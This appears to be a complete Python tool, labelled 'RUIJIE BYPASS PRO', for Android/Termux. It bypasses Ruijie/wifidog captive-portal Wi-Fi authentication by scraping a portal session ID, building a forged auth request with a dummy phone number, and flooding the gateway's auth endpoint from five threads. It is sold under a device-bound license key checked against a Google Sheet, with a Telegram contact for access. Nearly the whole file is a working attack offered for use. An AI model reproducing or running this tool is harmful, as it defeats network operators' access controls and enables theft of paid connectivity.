import requests
import re
import urllib3
import time
import threading
import logging
import random
import os
import sys
import json
import subprocess
import hashlib
from datetime import datetime
from urllib.parse import urlparse, parse_qs, urljoin

# SSL Warning ပိတ်ခြင်း
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ===============================
# CONFIG & SETTINGS
# ===============================
PING_THREADS = 5 # (သတ်မှတ်ချက်အတိုင်း 5 ထားရှိသည်)
MIN_INTERVAL = 0.01
MAX_INTERVAL = 0.05
DEBUG = False

SHEET_ID = "114uZK0t6csaet28GXuojavKecxsArRSvi2AYV1_xotQ"
SHEET_CSV_URL = f"https://docs.google.com/spreadsheets/d/{SHEET_ID}/export?format=csv&gid=0"
CACHE_FILE = ".sys_cache.json"

HEADERS = {
    'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
    'Connection': 'keep-alive'
}

# COLOR SYSTEM
RED = "\033[1;91m"
GREEN = "\033[1;92m"
YELLOW = "\033[1;93m"
BLUE = "\033[1;94m"
MAGENTA = "\033[1;95m"
CYAN = "\033[1;96m"
WHITE = "\033[1;97m"
RESET = "\033[0m"

stop_event = threading.Event()
CURRENT_EXPIRY_DISPLAY = "Syncing..."

# ===============================
# SYSTEM UTILS (STABLE KEY)
# ===============================
def get_system_key():
    """
    Termux ပြန်တင်သော်လည်း Key မပြောင်းစေရန် Hardware ID များကိုသာ အသုံးပြုသည်
    """
    try:
        # Hardware ID များ ရယူခြင်း
        cpu = subprocess.check_output("getprop ro.board.platform", shell=True).decode().strip()
        serial = subprocess.check_output("getprop ro.serialno", shell=True).decode().strip()
        model = subprocess.check_output("getprop ro.product.model", shell=True).decode().strip()
        
        combined = f"STABLE-{cpu}-{serial}-{model}"
        final_hash = hashlib.sha256(combined.encode()).hexdigest().upper()
        return f"TK-{final_hash[:10]}"
    except:
        return "TK-UNKNOWN-ID"

def check_real_internet():
    try:
        requests.get("http://www.google.com", timeout=3, headers=HEADERS)
        return True
    except:
        return False

# ===============================
# REAL-TIME AUTH & VALIDATION (5 MIN SYNC)
# ===============================
def validate_key_remote():
    global CURRENT_EXPIRY_DISPLAY
    my_key = get_system_key()
    
    try:
        response = requests.get(SHEET_CSV_URL, timeout=8)
        if response.status_code == 200:
            lines = response.text.strip().split('\n')
            found = False
            for line in lines:
                data = line.split(',')
                if len(data) >= 2:
                    sheet_key = data[0].strip().strip('"')
                    expiry_str = data[1].strip().strip('"')
                    
                    if sheet_key == my_key:
                        found = True
                        is_ok, msg = validate_time(expiry_str)
                        if is_ok:
                            save_cache(my_key, expiry_str)
                            return True, msg
                        else:
                            return False, "Expired"
            if not found:
                return False, "Key Not Found"
    except:
        cache = load_cache()
        if cache and cache['key'] == my_key:
            return validate_time(cache['expiry'])
            
    return False, "Sync Error"

def validate_time(expiry_str):
    global CURRENT_EXPIRY_DISPLAY
    try:
        if expiry_str.upper() == "LIFETIME":
            CURRENT_EXPIRY_DISPLAY = "LIFETIME"
            return True, "Active"
            
        expiry_date = datetime.strptime(expiry_str, "%Y-%m-%d %H:%M")
        now = datetime.now()
        if now < expiry_date:
            remaining = expiry_date - now
            CURRENT_EXPIRY_DISPLAY = f"{remaining.days}d {remaining.seconds // 3600}h"
            return True, "Active"
        else:
            CURRENT_EXPIRY_DISPLAY = "EXPIRED"
            return False, "Expired"
    except:
        CURRENT_EXPIRY_DISPLAY = "LIFETIME"
        return True, "Active"

def save_cache(key, expiry):
    try:
        with open(CACHE_FILE, "w") as f:
            json.dump({"key": key, "expiry": expiry, "last": str(datetime.now())}, f)
    except: pass

def load_cache():
    if os.path.exists(CACHE_FILE):
        try:
            with open(CACHE_FILE, "r") as f: return json.load(f)
        except: return None
    return None

# ===============================
# UI & ENGINE
# ===============================
def banner():
    os.system('clear' if os.name == 'posix' else 'cls')
    print(f"""{MAGENTA}
  _____ _   _ ____  ____   ___    ____  _____  
 |_   _| | | |  _ \| __ ) / _ \  |  _ \| ____| 
   | | | | | | |_) |  _ \| | | | | |_) |  _|   
   | | | |_| |  _ <| |_) | |_| | |  __/| |___  
   |_|  \___/|_| \_\____/ \___/  |_|   |_____| 
    {CYAN}>> RUIJIE BYPASS PRO - STABLE V3 <<{RESET}
    {YELLOW}Key: {WHITE}{get_system_key()}
    {BLUE}Status: {GREEN}PREMIUM {MAGENTA}| {YELLOW}Exp: {WHITE}{CURRENT_EXPIRY_DISPLAY}{RESET}
    {CYAN}-----------------------------------------------{RESET}""")

def turbo_ping(auth_link, sid):
    session = requests.Session()
    session.headers.update(HEADERS)
    
    while not stop_event.is_set():
        try:
            session.get(auth_link, timeout=3, verify=False)
            print(f"{GREEN}⚡[CONNECTING]{RESET} {WHITE}SID:{sid[:8]} {GREEN}RUNNING...{RESET}          ", end="\r")
        except:
            time.sleep(1) # Connection lost ဖြစ်လျှင် ခဏနားပြီး ပြန်ကြိုးစားမည်
        time.sleep(random.uniform(MIN_INTERVAL, MAX_INTERVAL))

def start_engine():
    last_auth_check = 0
    
    while not stop_event.is_set():
        # 5 မိနစ်တစ်ခါမှ Key ပြန်စစ်မည် (300 စက္ကန့်)
        if time.time() - last_auth_check > 300:
            is_ok, msg = validate_key_remote()
            if not is_ok:
                print(f"\n{RED}[!] Access Denied: {msg}{RESET}")
                stop_event.set()
                return
            last_auth_check = time.time()
            banner()

        test_url = "http://connectivitycheck.gstatic.com/generate_204"
        try:
            r = requests.get(test_url, headers=HEADERS, allow_redirects=True, timeout=5)
            if r.status_code == 204 and r.url == test_url:
                time.sleep(5)
                continue

            portal_url = r.url
            r1 = requests.get(portal_url, headers=HEADERS, verify=False, timeout=5)
            
            path_match = re.search(r"location\.href\s*=\s*['\"]([^'\"]+)['\"]", r1.text)
            next_url = urljoin(portal_url, path_match.group(1)) if path_match else portal_url
            
            r2 = requests.get(next_url, headers=HEADERS, verify=False, timeout=5)
            sid = parse_qs(urlparse(r2.url).query).get('sessionId', [None])[0]
            
            if sid:
                params = parse_qs(urlparse(portal_url).query)
                gw_addr = params.get('gw_address', ['192.168.60.1'])[0]
                gw_port = params.get('gw_port', ['2060'])[0]
                auth_link = f"http://{gw_addr}:{gw_port}/wifidog/auth?token={sid}&phonenumber=12345"

                for _ in range(PING_THREADS):
                    t = threading.Thread(target=turbo_ping, args=(auth_link, sid), daemon=True)
                    t.start()
                
                # Connection Lost ဖြစ်မဖြစ် စောင့်ကြည့်သည့် Loop
                while not stop_event.is_set():
                    if not check_real_internet(): 
                        print(f"\n{YELLOW}[!] Connection Lost. Reconnecting...{RESET}")
                        break
                    time.sleep(10)
            else:
                time.sleep(3)
        except Exception:
            time.sleep(3) # Error တက်လျှင် ၃ စက္ကန့်နားပြီး Auto-Restart လုပ်မည်

if __name__ == "__main__":
    try:
        ok, message = validate_key_remote()
        
        if ok:
            start_engine()
        else:
            banner()
            print(f"\n{RED}==============================================={RESET}")
            print(f"{YELLOW}          ဝင်ရောက်ခွင့် ငြင်းပယ်ခံရသည်{RESET}")
            print(f"{RED}==============================================={RESET}")
            print(f"\n{CYAN}သင်၏ Unique ID ကို ကူးယူပါ:{RESET}\n{WHITE}{get_system_key()}{RESET}")
            print(f"\n{MAGENTA}အခြေအနေ:{RESET} {message}")
            print(f"\n{YELLOW}အသုံးပြုနည်း:{RESET}")
            print(f"၁။ အပေါ်က {WHITE}Unique ID{YELLOW} ကို Copy ကူးပါ။")
            print(f"၂။ ထို့နောက် Admin ထံသို့ ပေးပို့ပြီး Access တောင်းခံပါ။")
            print(f"၃။ Telegram: {GREEN}https://t.me/darkm998{RESET}")
            print(f"\n{RED}-----------------------------------------------{RESET}")
            sys.exit()
            
    except KeyboardInterrupt:
        stop_event.set()
        print(f"\n{RED}Script Stopped by User.{RESET}")
